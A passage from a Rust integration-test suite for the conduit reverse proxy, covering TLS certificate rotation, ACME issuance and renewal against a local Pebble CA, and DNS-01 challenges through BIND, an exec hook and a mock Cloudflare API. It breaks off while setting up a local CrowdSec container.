    let proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    wait_for_port(https_port);

    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let tls_load = load_until(stop.clone(), true, https_port);
    let plain_load = load_until(stop.clone(), false, http_port);
    // Handshaken before any rotation; must still serve a request afterwards.
    let (mut held, held_names) = tls_connect(https_port, "app.example.test").unwrap();
    thread::sleep(Duration::from_millis(300));

    let (wc, wk) = (dir.join("wild.crt"), dir.join("wild.key"));
    let wildcard = |tag: &str| {
        let host = format!("{tag}.example.test");
        self_signed(&dir, tag, &["*.example.test", "example.test", &host])
    };

    // 1. The way certbot renews: each live/ symlink is switched in turn, the key first,
    // so for a moment the new key sits next to the old certificate.
    let (c, k) = wildcard("rotated1");
    std::fs::rename(&k, &wk).unwrap();
    std::fs::rename(&c, &wc).unwrap();
    wait_until(
        "the certificate from rename",
        Duration::from_secs(10),
        || presented(https_port).contains(&"rotated1.example.test".to_string()),
    );

    // 2. Overwritten in place, the key well after the certificate: at least one reload
    // sees a certificate that does not match its key, must reject it, and keep serving.
    let (c, k) = wildcard("rotated2");
    std::fs::write(&wc, std::fs::read(&c).unwrap()).unwrap();
    thread::sleep(Duration::from_millis(1500)); // longer than tls.watch_interval
    assert!(
        presented(https_port).contains(&"rotated1.example.test".to_string()),
        "a certificate without its key went live"
    );
    std::fs::write(&wk, std::fs::read(&k).unwrap()).unwrap();
    wait_until(
        "the certificate written in place",
        Duration::from_secs(10),
        || presented(https_port).contains(&"rotated2.example.test".to_string()),
    );
    let m = http(admin, "localhost", "/metrics", &[]).body;
    let failures = metric(&m, "conduit_config_reloads_total", &["result=\"failure\""]);
    assert!(
        failures.unwrap_or(0.0) >= 1.0,
        "the mismatched pair was not rejected"
    );

    // 3. A configuration change, picked up from the file and by SIGHUP.
    let added = format!(
        "{cfg_text}  - id: added\n    hosts: [added.example.test]\n    upstream: http://127.0.0.1:{}\n",
        p.upstream
    );
    std::fs::write(&cfg_path, added).unwrap();
    signal(proxy.child.id(), "-HUP");
    wait_until("the added site", Duration::from_secs(10), || {
        http(http_port, "added.example.test", "/", &[]).status == 200
    });
    thread::sleep(Duration::from_millis(300));

    stop.store(true, Ordering::SeqCst);
    let (tls_ok, tls_failed, seen) = tls_load.join().unwrap();
    let (plain_ok, plain_failed, _) = plain_load.join().unwrap();
    assert!(
        tls_failed.is_empty() && plain_failed.is_empty(),
        "failures: https {tls_failed:?}, http {plain_failed:?}"
    );
    assert!(
        tls_ok > 20 && plain_ok > 50,
        "too little traffic: {tls_ok} https, {plain_ok} http"
    );
    assert!(
        seen.contains("rotated1.example.test") && seen.contains("rotated2.example.test"),
        "clients never saw both new certificates: {seen:?}"
    );

    // The connection made before both rotations still works, on its original certificate.
    assert!(!held_names.iter().any(|n| n.starts_with("rotated")));
    held.write_all(request("/", "app.example.test", &[]).as_bytes())
        .unwrap();
    assert_eq!(parse(&read_all(&mut held)).status, 200);

    assert_eq!(status_json(admin)["config"]["last_reload"]["ok"], true);
    eprintln!(
        "rotation: {tls_ok} https (new handshake each) and {plain_ok} http requests, 0 failures; \
         {} rejected reload(s)",
        failures.unwrap_or(0.0)
    );
}

fn wait_exit(child: &mut Child, timeout: Duration) -> std::process::ExitStatus {
    let deadline = Instant::now() + timeout;
    loop {
        if let Some(status) = child.try_wait().unwrap() {
            return status;
        }
        assert!(
            Instant::now() < deadline,
            "process {} did not exit",
            child.id()
        );
        thread::sleep(Duration::from_millis(50));
    }
}

/// Pebble, Let's Encrypt's test CA, and its DNS server in Docker on the host network. Every
/// name resolves to 127.0.0.1 and HTTP-01 is validated on port 5002, where conduit listens.
struct Pebble {
    containers: [String; 2],
}

const PEBBLE_TAG: &str = "2.10.1";

fn docker(args: &[&str]) -> String {
    let out = Command::new("docker").args(args).output().unwrap();
    assert!(
        out.status.success(),
        "docker {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

impl Pebble {
    fn start(dir: &Path) -> Pebble {
        Pebble::start_with_dns(dir, "127.0.0.1:8053")
    }

    /// Pebble asking `dns` for the records it validates (challtestsrv runs either way).
    fn start_with_dns(dir: &Path, resolver: &str) -> Pebble {
        let id = std::process::id();
        let dns = format!("conduit-test-challtestsrv-{id}");
        let ca = format!("conduit-test-pebble-{id}");
        let dns_image = format!("ghcr.io/letsencrypt/pebble-challtestsrv:{PEBBLE_TAG}");
        let ca_image = format!("ghcr.io/letsencrypt/pebble:{PEBBLE_TAG}");
        let pebble = Pebble {
            containers: [dns.clone(), ca.clone()],
        };
        docker(&[
            "run",
            "-d",
            "--rm",
            "--name",
            &dns,
            "--network",
            "host",
            &dns_image,
            "-defaultIPv4",
            "127.0.0.1",
            "-defaultIPv6",
            "",
            "-http01",
            "",
            "-https01",
            "",
            "-tlsalpn01",
            "",
            "-dnsserver",
            "127.0.0.1:8053",
            "-management",
            "127.0.0.1:8055",
        ]);
        docker(&[
            "run",
            "-d",
            "--rm",
            "--name",
            &ca,
            "--network",
            "host",
            "-e",
            "PEBBLE_VA_NOSLEEP=1",
            "-e",
            "PEBBLE_WFE_NONCEREJECT=0",
            &ca_image,
            "-dnsserver",
            resolver,
        ]);
        let root = dir.join("pebble.pem");
        docker(&[
            "cp",
            &format!("{ca}:/test/certs/pebble.minica.pem"),
            &root.to_string_lossy(),
        ]);
        wait_for_port(14000);
        pebble
    }
}

impl Drop for Pebble {
    fn drop(&mut self) {
        let _ = Command::new("docker")
            .args(["rm", "-f", &self.containers[0], &self.containers[1]])
            .output();
    }
}

/// Issuer common name, serial (hex) and DNS names of the certificate served for `sni`.
fn served(port: u16, sni: &str) -> Result<(String, String, Vec<String>), String> {
    let (s, mut names) = tls_connect(port, sni)?;
    let cert = s.ssl().peer_certificate().ok_or("no certificate")?;
    let issuer = cert
        .issuer_name()
        .entries_by_nid(Nid::COMMONNAME)
        .next()
        .and_then(|e| e.data().to_string().ok())
        .unwrap_or_default();
    let serial = cert.serial_number().to_bn().unwrap().to_hex_str().unwrap();
    names.sort();
    Ok((issuer, serial.to_string(), names))
}

/// Key and certificate for `names` in one PEM, two days from expiry after 85 days.
fn expiring(names: &[&str]) -> Vec<u8> {
    let group = EcGroup::from_curve_name(Nid::X9_62_PRIME256V1).unwrap();
    let key = PKey::from_ec_key(EcKey::generate(&group).unwrap()).unwrap();
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;
    let mut b = X509Builder::new().unwrap();
    b.set_version(2).unwrap();
    let mut serial = BigNum::new().unwrap();
    serial.rand(64, MsbOption::MAYBE_ZERO, false).unwrap();
    b.set_serial_number(&serial.to_asn1_integer().unwrap())
        .unwrap();
    let mut subject = X509NameBuilder::new().unwrap();
    subject
        .append_entry_by_nid(Nid::COMMONNAME, "expiring")
        .unwrap();
    let subject = subject.build();
    b.set_subject_name(&subject).unwrap();
    b.set_issuer_name(&subject).unwrap();
    b.set_pubkey(&key).unwrap();
    b.set_not_before(&Asn1Time::from_unix(now - 85 * 86_400).unwrap())
        .unwrap();
    b.set_not_after(&Asn1Time::from_unix(now + 2 * 86_400).unwrap())
        .unwrap();
    let mut san = SubjectAlternativeName::new();
    for n in names {
        san.dns(n);
    }
    let ext = san.build(&b.x509v3_context(None, None)).unwrap();
    b.append_extension(ext).unwrap();
    b.sign(&key, MessageDigest::sha256()).unwrap();
    let mut pem = b.build().to_pem().unwrap();
    pem.extend(key.private_key_to_pem_pkcs8().unwrap());
    pem
}

fn mode(path: &Path) -> u32 {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).unwrap().permissions().mode() & 0o777
}

/// ACME end to end against Pebble: issuance on start, a restart that reuses the stored
/// certificate, renewal of an expiring one under HTTPS load with no failed request, and a
/// refused order that is reported and retried later without touching the other site.
/// Needs Docker: `mise run test-acme`.
#[test]
#[ignore = "needs docker; run with `mise run test-acme`"]
fn acme_with_pebble() {
    let dir = test_dir("acme");
    let _pebble = Pebble::start(&dir);
    let (upstream, _) = echo_upstream();
    let (https_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    let config = |extra: &str| {
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:5002"]
  https: ["127.0.0.1:{https_port}"]
admin:
  listen: "127.0.0.1:{admin}"
tls:
  watch_interval: 1s
  acme:
    directory: https://localhost:14000/dir
    ca_file: {d}/pebble.pem
    storage: {d}/acme
    email: ops@acme.test
sites:
  - id: shop
    hosts: [shop.acme.test, www.shop.acme.test]
    upstream: http://127.0.0.1:{upstream}
    acme: true
    force_https: true
{extra}"#,
            d = dir.display()
        )
    };
    std::fs::write(&cfg_path, config("")).unwrap();
    let mut proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(https_port);
    let names = vec![
        "shop.acme.test".to_string(),
        "www.shop.acme.test".to_string(),
    ];
    let orders = |result: &str| {
        let m = http(admin, "localhost", "/metrics", &[]).body;
        metric(
            &m,
            "conduit_acme_orders_total",
            &[&format!("result=\"{result}\"")],
        )
        .unwrap_or(-1.0)
    };

    // 1. Issued on start; until then the handshake for these names fails.
    let started = Instant::now();
    let mut first = None;
    wait_until(
        "the first ACME certificate",
        Duration::from_secs(90),
        || {
            first = served(https_port, "shop.acme.test")
                .ok()
                .filter(|(issuer, _, _)| issuer.starts_with("Pebble"));
            first.is_some()
        },
    );
    let (issuer, serial1, got) = first.unwrap();
    eprintln!(
        "acme: issued by {issuer:?} in {:.1}s",
        started.elapsed().as_secs_f64()
    );
    assert_eq!(got, names);
    let (r, _) = https(https_port, "www.shop.acme.test", "/").unwrap();
    assert_eq!(r.status, 200, "{r:?}");
    let r = http(5002, "shop.acme.test", "/page", &[]);
    assert_eq!(r.status, 301, "{r:?}");
    assert_eq!(orders("success"), 1.0);
    let status = status_json(admin);
    let site = &status["acme"]["sites"][0];
    assert_eq!(site["id"], "shop", "{status}");
    assert_eq!(site["renew_window_from_ca"], true, "{site}");
    assert!(
        site["renew_at"].is_string() && site["last_error"].is_null(),
        "{site}"
    );
    let file = PathBuf::from(site["file"].as_str().unwrap());
    assert_eq!(mode(&file), 0o600);
    assert_eq!(mode(&file.with_file_name("account.json")), 0o600);
    assert_eq!(mode(&dir.join("acme")), 0o700);

    // 2. A restart serves the stored certificate at once and orders nothing.
    signal(proxy.child.id(), "-TERM");
    wait_exit(&mut proxy.child, Duration::from_secs(10));
    proxy.child = spawn(&cfg_path, &[], "conduit2.log");
    wait_for_port(https_port);
    let (_, serial, _) = served(https_port, "shop.acme.test").unwrap();
    assert_eq!(serial, serial1);
    thread::sleep(Duration::from_secs(2));
    assert_eq!(orders("success"), 0.0);

    // 3. An expiring certificate is renewed while HTTPS traffic keeps flowing.
    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let load = {
        let stop = stop.clone();
        thread::spawn(move || {
            let (mut ok, mut failed, mut serials) = (0, Vec::new(), BTreeSet::new());
            while !stop.load(Ordering::SeqCst) {
                match served(https_port, "shop.acme.test") {
                    Ok((_, serial, _)) => match https(https_port, "shop.acme.test", "/") {
                        Ok((r, _)) if r.status == 200 => {
                            ok += 1;
                            serials.insert(serial);
                        }
                        Ok((r, _)) => failed.push(format!("status {}", r.status)),
                        Err(e) => failed.push(e),
                    },
                    Err(e) => failed.push(e),
                }
            }
            (ok, failed, serials)
        })
    };
    thread::sleep(Duration::from_millis(500));
    let tmp = file.with_extension("test");
    std::fs::write(&tmp, expiring(&["shop.acme.test", "www.shop.acme.test"])).unwrap();
    std::fs::rename(&tmp, &file).unwrap();
    let mut renewed = String::new();
    wait_until(
        "the renewed certificate",
        Duration::from_secs(90),
        || match served(https_port, "shop.acme.test") {
            Ok((issuer, serial, _)) if issuer.starts_with("Pebble") && serial != serial1 => {
                renewed = serial;
                true
            }
            _ => false,
        },
    );
    thread::sleep(Duration::from_millis(500));
    stop.store(true, Ordering::SeqCst);
    let (ok, failed, serials) = load.join().unwrap();
    assert!(failed.is_empty(), "failed during renewal: {failed:?}");
    assert!(serials.contains(&renewed), "{serials:?}");
    assert_eq!(orders("success"), 1.0);
    eprintln!(
        "acme: renewed under load, {ok} HTTPS requests, 0 failures, {} certificates seen",
        serials.len()
    );

    // 4. A name the CA refuses: reported, retried later, the other site keeps its certificate.
    std::fs::write(
        &cfg_path,
        config(&format!(
            "  - {{ id: blocked, hosts: [blocked-domain.example], upstream: \"http://127.0.0.1:{upstream}\", acme: true }}\n"
        )),
    )
    .unwrap();
    let mut blocked = serde_json::Value::Null;
    wait_until("the refused order", Duration::from_secs(30), || {
        let s = status_json(admin);
        blocked = s["acme"]["sites"]
            .as_array()
            .and_then(|a| a.iter().find(|x| x["id"] == "blocked").cloned())
            .unwrap_or_default();
        blocked["last_error"].is_string()
    });
    eprintln!("acme: refused order reported as {}", blocked["last_error"]);
    assert!(blocked["retry_at"].is_string(), "{blocked}");
    assert_eq!(orders("failure"), 1.0);
    let (_, serial, _) = served(https_port, "shop.acme.test").unwrap();
    assert_eq!(serial, renewed);
}

/// BIND 9 on 127.0.0.1:10053, primary for `bind.test`, taking TXT updates below it signed
/// with `conduit-key` (HMAC-SHA256, secret `secret`). Removed on drop.
struct Bind(String);

const BIND_SECRET: &str = "c2VjcmV0LWZvci1jb25kdWl0LXRlc3RzLTMyYnl0ZXMh";

impl Bind {
    fn start(dir: &Path) -> Bind {
        let conf = dir.join("bind");
        std::fs::create_dir_all(&conf).unwrap();
        std::fs::write(
            conf.join("named.conf"),
            format!(
                r#"options {{
  directory "/etc/bind";
  listen-on port 10053 {{ 127.0.0.1; }};
  listen-on-v6 {{ none; }};
  recursion no;
  dnssec-validation no;
  allow-query {{ any; }};
  pid-file none;
}};
key "conduit-key" {{ algorithm hmac-sha256; secret "{BIND_SECRET}"; }};
zone "bind.test" {{
  type primary;
  file "/etc/bind/bind.test.zone";
  update-policy {{ grant conduit-key zonesub TXT; }};
}};
"#
            ),
        )
        .unwrap();
        std::fs::write(
            conf.join("bind.test.zone"),
            "$TTL 60\n@ IN SOA ns.bind.test. admin.bind.test. 1 60 60 600 60\n@ IN NS ns.bind.test.\nns IN A 127.0.0.1\n",
        )
        .unwrap();
        // named runs as its own user and writes a journal beside the zone.
        for p in [
            conf.clone(),
            conf.join("named.conf"),
            conf.join("bind.test.zone"),
        ] {
            std::fs::set_permissions(&p, std::os::unix::fs::PermissionsExt::from_mode(0o777))
                .unwrap();
        }
        let name = format!("conduit-test-bind-{}", std::process::id());
        docker(&[
            "run",
            "-d",
            "--rm",
            "--name",
            &name,
            "--network",
            "host",
            "-v",
            &format!("{}:/etc/bind", conf.display()),
            "docker.io/internetsystemsconsortium/bind9:9.20",
            "-g",
            "-c",
            "/etc/bind/named.conf",
        ]);
        let bind = Bind(name);
        wait_until("BIND to answer", Duration::from_secs(30), || {
            conduit::dns::is_zone_at(
                "127.0.0.1:10053".parse().unwrap(),
                Duration::from_millis(500),
                "bind.test",
            )
            .unwrap_or(false)
        });
        bind
    }
}

impl Drop for Bind {
    fn drop(&mut self) {
        let _ = Command::new("docker").args(["rm", "-f", &self.0]).output();
    }
}

/// DNS-01 through RFC 2136 against a real BIND, which Pebble asks: a wildcard certificate
/// with the zone found by SOA, TSIG-signed updates BIND accepts (and a wrong secret it
/// refuses), the server's signed answers checked, the records deleted afterwards. Needs
/// Docker: `mise run test-acme`.
#[test]
#[ignore = "needs docker; run with `mise run test-acme`"]
fn acme_rfc2136_with_pebble_and_bind() {
    let dir = test_dir("acme-rfc2136");
    let _bind = Bind::start(&dir);
    let _pebble = Pebble::start_with_dns(&dir, "127.0.0.1:10053");
    let server: std::net::SocketAddr = "127.0.0.1:10053".parse().unwrap();
    let txt = |name: &str| conduit::dns::txt_at(server, Duration::from_secs(1), name).unwrap();

    // A wrong secret: BIND refuses the update and says why.
    let wrong = conduit::acme_dns::rfc2136::TsigKey {
        name: "conduit-key".into(),
        alg: conduit::acme_dns::rfc2136::Alg::Sha256,
        secret: b"not the secret".to_vec(),
    };
    let e = conduit::acme_dns::rfc2136::update(
        server,
        Some(&wrong),
        "bind.test",
        "_acme-challenge.x.bind.test",
        "v",
        true,
    )
    .unwrap_err();
    assert!(e.contains("BADSIG"), "{e}");
    assert!(txt("_acme-challenge.x.bind.test").is_empty());

    std::fs::write(dir.join("tsig-secret"), format!("{BIND_SECRET}\n")).unwrap();
    let (upstream, _) = echo_upstream();
    let (https_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  https: ["127.0.0.1:{https_port}"]
admin:
  listen: "127.0.0.1:{admin}"
tls:
  watch_interval: 1s
  acme:
    directory: https://localhost:14000/dir
    ca_file: {d}/pebble.pem
    storage: {d}/acme
    dns:
      provider: rfc2136
      server: 127.0.0.1:10053
      tsig_key: conduit-key
      tsig_secret_file: {d}/tsig-secret
      propagation_timeout: 30s
sites:
  - id: wild
    hosts: ["*.bind.test", bind.test]
    upstream: http://127.0.0.1:{upstream}
    acme: true
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(https_port);
    let started = Instant::now();
    let mut first = None;
    wait_until(
        "the wildcard certificate over RFC 2136",
        Duration::from_secs(90),
        || {
            first = served(https_port, "app.bind.test")
                .ok()
                .filter(|(issuer, _, _)| issuer.starts_with("Pebble"));
            first.is_some()
        },
    );
    let (issuer, _, names) = first.unwrap();
    eprintln!(
        "acme rfc2136: issued by {issuer:?} in {:.1}s",
        started.elapsed().as_secs_f64()
    );
    assert_eq!(names, ["*.bind.test", "bind.test"]);
    wait_until("the records removed", Duration::from_secs(10), || {
        txt("_acme-challenge.bind.test").is_empty()
    });
    let status = status_json(admin);
    assert!(
        status["acme"]["sites"][0]["last_error"].is_null(),
        "{status}"
    );
    let log = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(
        log.contains("added to zone bind.test at 127.0.0.1:10053"),
        "{log}"
    );
    assert!(!log.contains("could not remove"), "{log}");
}

/// DNS-01 through an operator's command (`exec`): a script that publishes into
/// pebble-challtestsrv, called with add and remove. Needs Docker: `mise run test-acme`.
#[test]
#[ignore = "needs docker; run with `mise run test-acme`"]
fn acme_exec_with_pebble() {
    let dir = test_dir("acme-exec");
    let _pebble = Pebble::start(&dir);
    let calls = dir.join("calls");
    let hook = dir.join("hook.sh");
    std::fs::write(
        &hook,
        format!(
            r#"#!/bin/sh
echo "$1 $2" >> {calls}
case "$1" in
  add) body="{{\"host\": \"$2.\", \"value\": \"$3\"}}"; path=set-txt ;;
  remove) body="{{\"host\": \"$2.\"}}"; path=clear-txt ;;
  *) exit 2 ;;
esac
curl -fsS -X POST -d "$body" http://127.0.0.1:8055/$path
"#,
            calls = calls.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&hook, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let (upstream, _) = echo_upstream();
    let https_port = free_port();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  https: ["127.0.0.1:{https_port}"]
tls:
  watch_interval: 1s
  acme:
    directory: https://localhost:14000/dir
    ca_file: {d}/pebble.pem
    storage: {d}/acme
    dns:
      provider: exec
      command: ["{hook}"]
      nameservers: ["127.0.0.1:8053"]
      propagation_timeout: 30s
sites:
  - id: intranet
    hosts: [wiki.intranet.test]
    upstream: http://127.0.0.1:{upstream}
    acme: true
    acme_challenge: dns
"#,
            d = dir.display(),
            hook = hook.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(https_port);
    wait_until("the certificate over exec", Duration::from_secs(90), || {
        served(https_port, "wiki.intranet.test").is_ok_and(|(issuer, _, names)| {
            issuer.starts_with("Pebble") && names == ["wiki.intranet.test"]
        })
    });
    wait_until("the remove call", Duration::from_secs(10), || {
        std::fs::read_to_string(&calls).is_ok_and(|c| c.contains("remove"))
    });
    assert_eq!(
        std::fs::read_to_string(&calls).unwrap(),
        "add _acme-challenge.wiki.intranet.test\nremove _acme-challenge.wiki.intranet.test\n"
    );
}

/// A POST of `body` (JSON) to pebble-challtestsrv's management API.
fn challtestsrv(path: &str, body: &str) {
    let mut s = TcpStream::connect(("127.0.0.1", 8055)).unwrap();
    write!(
        s,
        "POST {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    )
    .unwrap();
    let mut answer = String::new();
    let _ = s.read_to_string(&mut answer);
    assert!(answer.starts_with("HTTP/1.1 200"), "{path}: {answer}");
}

/// A Cloudflare API for one zone, `acme.test`, that publishes its TXT records through
/// pebble-challtestsrv's DNS server (Pebble asks that one). Returns its URL and the record
/// names created and deleted.
#[allow(clippy::type_complexity)]
fn cloudflare_for_pebble() -> (String, Arc<Mutex<(Vec<String>, Vec<String>)>>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(Mutex::new((Vec::new(), Vec::new())));
    let log = seen.clone();
    thread::spawn(move || {
        let mut ids: HashMap<String, String> = HashMap::new();
        for stream in listener.incoming().flatten() {
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            let mut line = String::new();
            reader.read_line(&mut line).unwrap();
            let mut parts = line.split_whitespace();
            let (method, path) = (
                parts.next().unwrap_or_default().to_string(),
                parts.next().unwrap_or_default().to_string(),
            );
            let (mut len, mut auth) = (0, String::new());
            loop {
                let mut h = String::new();
                reader.read_line(&mut h).unwrap();
                if h == "\r\n" {
                    break;
                }
                let lower = h.to_ascii_lowercase();
                if let Some(v) = lower.strip_prefix("content-length:") {
                    len = v.trim().parse().unwrap();
                }
                if lower.starts_with("authorization:") {
                    auth = h["authorization:".len()..].trim().to_string();
                }
            }
            let mut body = vec![0; len];
            reader.read_exact(&mut body).unwrap();
            let ok = |result: serde_json::Value| serde_json::json!({"success": true, "errors": [], "result": result});
            let answer = if auth != "Bearer pebble-token" {
                serde_json::json!({"success": false, "errors": [{"code": 9109, "message": "Invalid access token"}]})
            } else if method == "GET" && path == "/zones?name=acme.test" {
                ok(serde_json::json!([{"id": "z1", "name": "acme.test", "name_servers": []}]))
            } else if method == "GET" {
                ok(serde_json::json!([]))
            } else if method == "POST" {
                let v: serde_json::Value = serde_json::from_slice(&body).unwrap();
                let name = v["name"].as_str().unwrap().to_string();
                let value = v["content"].as_str().unwrap().trim_matches('"').to_string();
                challtestsrv(
                    "/set-txt",
                    &serde_json::json!({"host": format!("{name}."), "value": value}).to_string(),
                );
                let id = format!("r{}", ids.len() + 1);
                ids.insert(id.clone(), name.clone());
                log.lock().unwrap().0.push(name);
                ok(serde_json::json!({"id": id}))
            } else {
                let id = path.rsplit('/').next().unwrap_or_default();
                let name = ids.get(id).cloned().unwrap_or_default();
                challtestsrv(
                    "/clear-txt",
                    &serde_json::json!({"host": format!("{name}.")}).to_string(),
                );
                log.lock().unwrap().1.push(name);
                ok(serde_json::json!({"id": id}))
            };
            let text = answer.to_string();
            let mut s = stream;
            let _ = write!(
                s,
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{text}",
                text.len()
            );
        }
    });
    (format!("http://127.0.0.1:{port}"), seen)
}

/// DNS-01 against Pebble: a wildcard certificate, without listen.http, published through a
/// Cloudflare-shaped API and checked on the zone's server before the CA is told to look; the
/// records are gone afterwards. Needs Docker: `mise run test-acme`.
#[test]
#[ignore = "needs docker; run with `mise run test-acme`"]
fn acme_dns_with_pebble() {
    let dir = test_dir("acme-dns");
    let _pebble = Pebble::start(&dir);
    let (upstream, _) = echo_upstream();
    let (api, seen) = cloudflare_for_pebble();
    std::fs::write(dir.join("cf-token"), "pebble-token\n").unwrap();
    let (https_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  https: ["127.0.0.1:{https_port}"]
admin:
  listen: "127.0.0.1:{admin}"
tls:
  watch_interval: 1s
  acme:
    directory: https://localhost:14000/dir
    ca_file: {d}/pebble.pem
    storage: {d}/acme
    dns:
      provider: cloudflare
      api_token_file: {d}/cf-token
      api_url: {api}
      nameservers: ["127.0.0.1:8053"]
      propagation_timeout: 30s
sites:
  - id: wild
    hosts: ["*.wild.acme.test", wild.acme.test]
    upstream: http://127.0.0.1:{upstream}
    acme: true
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(https_port);
    let started = Instant::now();
    let mut first = None;
    wait_until(
        "the wildcard ACME certificate",
        Duration::from_secs(90),
        || {
            first = served(https_port, "any.wild.acme.test")
                .ok()
                .filter(|(issuer, _, _)| issuer.starts_with("Pebble"));
            first.is_some()
        },
    );
    let (issuer, _, names) = first.unwrap();
    eprintln!(
        "acme dns-01: issued by {issuer:?} in {:.1}s",
        started.elapsed().as_secs_f64()
    );
    assert_eq!(names, ["*.wild.acme.test", "wild.acme.test"]);
    // The bare name and any one label below it, from the same certificate.
    let (_, _, apex) = served(https_port, "wild.acme.test").unwrap();
    assert_eq!(apex, names);
    let (r, _) = https(https_port, "other.wild.acme.test", "/").unwrap();
    assert_eq!(r.status, 200, "{r:?}");
    // Both names are proven at _acme-challenge.wild.acme.test (two values), and every
    // record created was deleted once the order ended.
    wait_until("the records removed", Duration::from_secs(10), || {
        let s = seen.lock().unwrap();
        s.1.len() == s.0.len()
    });
    let (mut created, mut deleted) = seen.lock().unwrap().clone();
    created.sort();
    deleted.sort();
    assert_eq!(
        created,
        [
            "_acme-challenge.wild.acme.test",
            "_acme-challenge.wild.acme.test"
        ]
    );
    assert_eq!(deleted, created);
    let status = status_json(admin);
    let site = &status["acme"]["sites"][0];
    assert!(site["last_error"].is_null(), "{site}");
}

/// A local CrowdSec (LAPI and AppSec) in Docker, reading conduit's access log with the parser
/// from `deploy/crowdsec`. AppSec runs the default rules plus a test rule that refuses
/// bodies containing `conduit-evil-marker`.
struct CrowdSec {
    name: String,
    lapi: u16,
    appsec: u16,
}

const CROWDSEC_TAG: &str = "v1.8.2";
const BOUNCER_KEY: &str = "conduit-e2e-bouncer-key-0123456789";

/// Like `http`, but sends `raw` as it is and returns `None` when nothing answers.
fn exchange(port: u16, raw: &[u8]) -> Option<Resp> {
    let mut s = TcpStream::connect(("127.0.0.1", port)).ok()?;
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(raw).ok()?;
    let r = parse(&read_all(&mut s));
    (r.status != 0).then_some(r)
}

impl CrowdSec {
    fn start(dir: &Path) -> CrowdSec {
        let cs = CrowdSec {
            name: format!("conduit-test-crowdsec-{}", std::process::id()),
            lapi: free_port(),
            appsec: free_port(),
        };
        let etc = dir.join("crowdsec");
        std::fs::create_dir_all(&etc).unwrap();
        std::fs::create_dir_all(dir.join("log")).unwrap();
        // The file source tails files that exist when it starts.
        std::fs::write(dir.join("log/access.log"), b"").unwrap();
        let files = [
            (
                "acquis-conduit.yaml",
                "filenames:\n  - /var/log/conduit/access.log\nlabels:\n  type: conduit\n",
            ),
            (
                "acquis-appsec.yaml",
                "appsec_configs:\n  - crowdsecurity/appsec-default\n  - conduit-test/body-marker\n\
                 labels:\n  type: appsec\nlisten_addr: 0.0.0.0:7422\nsource: appsec\n",
            ),
            (
                "rule.yaml",
                "name: conduit-test/body-marker\ndescription: test marker in the body\nrules:\n\
                 \x20 - zones: [RAW_BODY]\n    transform: [lowercase]\n    match: { type: contains, value: conduit-evil-marker }\n\
                 labels:\n  type: exploit\n  service: http\n  confidence: 3\n  spoofable: 0\n  behavior: \"http:exploit\"\n  label: marker\n",
            ),
            (
                "rule-config.yaml",
                "name: conduit-test/body-marker\ndefault_remediation: ban\ninband_rules:\n  - conduit-test/body-marker\n",
            ),
        ];
        for (name, text) in files {
            std::fs::write(etc.join(name), text).unwrap();
        }
        let parser =
            Path::new(env!("CARGO_MANIFEST_DIR")).join("deploy/crowdsec/conduit-logs.yaml");
        let mount = |src: &Path, dst: &str| format!("{}:{dst}:ro", src.display());
        let deploy = Path::new(env!("CARGO_MANIFEST_DIR")).join("deploy/crowdsec");
        let scenario = |name: &str| {
            mount(
                &deploy.join(name),
                &format!("/etc/crowdsec/scenarios/{name}"),
            )
        };
        docker(&[
            "run",
            "-d",
            "--name",
            &cs.name,
            "-e",
            "DISABLE_ONLINE_API=true",
            "-e",
            &format!("BOUNCER_KEY_conduit={BOUNCER_KEY}"),
            "-e",
            "COLLECTIONS=crowdsecurity/base-http-scenarios crowdsecurity/appsec-virtual-patching crowdsecurity/appsec-generic-rules",
            // An anonymous volume, removed with the container: CrowdSec insists on one.
            "-v",
            "/var/lib/crowdsec/data",
            "-v",
            &format!("{}:/var/log/conduit", dir.join("log").display()),
            "-v",
            &mount(
